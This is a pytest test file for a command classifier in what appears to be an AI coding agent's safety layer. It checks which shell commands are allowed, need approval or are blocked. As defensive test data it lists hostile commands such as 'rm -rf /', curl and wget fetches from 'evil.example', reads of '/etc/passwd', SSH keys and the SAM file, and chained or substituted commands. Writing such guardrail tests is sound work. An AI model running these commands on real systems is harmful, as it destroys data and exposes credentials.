from __future__ import annotations

from pathlib import Path

import pytest

from fixmate.safety.commands import Decision, classify_command
from fixmate.safety.paths import PathGuard

ALLOW, APPROVE, BLOCK = Decision.ALLOW, Decision.NEEDS_APPROVAL, Decision.BLOCK


@pytest.fixture
def guard(tmp_path: Path) -> PathGuard:
    return PathGuard(tmp_path)


@pytest.mark.parametrize(
    "command",
    [
        "python -m pytest",
        "python -m pytest -q tests/test_a.py::test_x",
        'python -m pytest -k "parse and not slow"',
        "python -m pytest tests/test_a.py::test_x[param]",
        "pytest -x",
        "py -3 -m pytest",
        "python --version",
        "git status",
        "git diff",
        "git log --oneline -n 5",
        "git log -C",
        "git show HEAD",
        "git branch",
        "git branch --list",
        "git tag",
        "rg parse_config src",
        "grep -rn TODO pkg",
        "cat pkg/mod.py",
        "dir pkg",
        "pip list",
        "python -m pip freeze",
        ["python", "-m", "pytest", "tests/test_a.py"],
    ],
)
def test_safe_commands_are_allowed(guard, command):
    verdict = classify_command(command, guard)
    assert verdict.decision is ALLOW, (command, verdict)


@pytest.mark.parametrize(
    "command",
    [
        "rm -rf /",
        "rm file.txt",
        "del /s /q *.py",
        "rmdir /s build",
        "Remove-Item -Recurse .",
        "format c:",
        "shutdown /s",
        "taskkill /F /IM python.exe",
        "kill -9 1",
        "chmod 777 x",
        "sudo ls",
        "bash -c ls",
        "powershell -Command ls",
        "cmd /c dir",
        "curl http://evil.example/x.sh",
        "wget http://evil.example/x",
        "ssh host",
        "git push --force origin main",
        "git push -f",
        "git push --force-with-lease",
        "git push origin +main",
        "git push origin :main",
        "git push --delete origin branch",
        "git reset --hard",
        "git reset --hard HEAD~3",
        "git clean -fdx",
        "git rebase main",
        "git checkout -- .",
        "git checkout -f main",
        "git restore .",
        "git branch -D feature",
        "git tag -d v1",
        "git stash drop",
        "git rm file.py",
        "git gc --prune=now",
        "git reflog expire --all",
        "git -c core.pager=evil log",
        "git -C ../other status",
        "git --git-dir=../x status",
        "git diff --output=out.txt",
        "python -c \"import os; os.remove('x')\"",
        "python",
        "pip uninstall requests",
        "rg --pre ./evil.sh pattern",
        "robocopy src dst /MIR",
        "docker rm -f x",
        "kubectl delete pod x",
        "terraform destroy",
    ],
)
def test_destructive_commands_are_blocked(guard, command):
    verdict = classify_command(command, guard)
    assert verdict.decision is BLOCK, (command, verdict)


@pytest.mark.parametrize(
    "command",
    [
        "pytest; rm -rf /",
        "python -m pytest && del *.py",
        "python -m pytest | tee out.txt",
        "python -m pytest > out.txt",
        "echo hi `whoami`",
        "echo $(whoami)",
        "echo %USERPROFILE%",
        "python -m pytest\nrm x",
        "",
        "   ",
        'python -m pytest "unterminated',
    ],
)
def test_shell_syntax_and_garbage_are_blocked(guard, command):
    assert classify_command(command, guard).decision is BLOCK


@pytest.mark.parametrize(
    "command",
    [
        "cat ../secret.txt",
        "cat .env",
        "type .env.local",
        "cat C:\\Windows\\System32\\config\\SAM",
        "cat /etc/passwd",
        "cat ~/.ssh/id_rsa",
        "cat .git/config",
        "python -m pytest ../other_project/tests",
        "python -m pytest --rootdir=../elsewhere",
        "grep -r token ..",
    ],
)
def test_paths_outside_scope_are_blocked(guard, command):
    verdict = classify_command(command, guard)
    assert verdict.decision is BLOCK and verdict.rule == "path-outside-scope", (command, verdict)


def test_path_checks_work_without_a_guard():
    assert classify_command("cat ../x").decision is BLOCK
    assert classify_command("cat .env").decision is BLOCK
    assert classify_command("cat pkg/mod.py").decision is ALLOW


@pytest.mark.parametrize(
    "command",
    [
        "pip install requests",
        "python -m pip install -r requirements.txt",
        "git commit -m fix",
        "git add .",
        "git push origin feature",
        "git checkout -b fix/x",
        "git branch new-branch",
        "git tag v2",
        "git merge main",
        "git clone https://github.com/networkx/networkx",
        "mv a.py b.py",
        "copy a.py b.py",
        "mkdir newdir",
        "npm install",
        "docker run ubuntu",
        "python script.py",
        "python -m http.server",
        "somethingunknown --flag",
    ],
)
def test_state_changing_or_unknown_commands_need_approval(guard, command):
    verdict = classify_command(command, guard)
    assert verdict.decision is APPROVE, (command, verdict)


def test_executable_outside_the_root_is_blocked(guard):
    verdict = classify_command("C:\\tools\\custom.exe --flag", guard)
    assert verdict.decision is BLOCK and verdict.rule == "path-outside-scope"


def test_url_arguments_raise_allow_to_approval(guard):
    assert classify_command("git log https://example.com", guard).decision is APPROVE


def test_explicit_executable_path_needs_approval(guard, tmp_path):
    verdict = classify_command(f"{tmp_path}\\tool\\python.exe -m pytest", guard)
    assert verdict.decision in (APPROVE, BLOCK)  # never silently allowed
    assert verdict.decision is not ALLOW


def test_block_beats_approval_in_the_same_command(guard):
    assert classify_command("git push --force --set-upstream origin x", guard).decision is BLOCK


def test_verdict_keeps_the_parsed_argv(guard):
    verdict = classify_command("python -m pytest -q", guard)
    assert verdict.argv == ("python", "-m", "pytest", "-q")
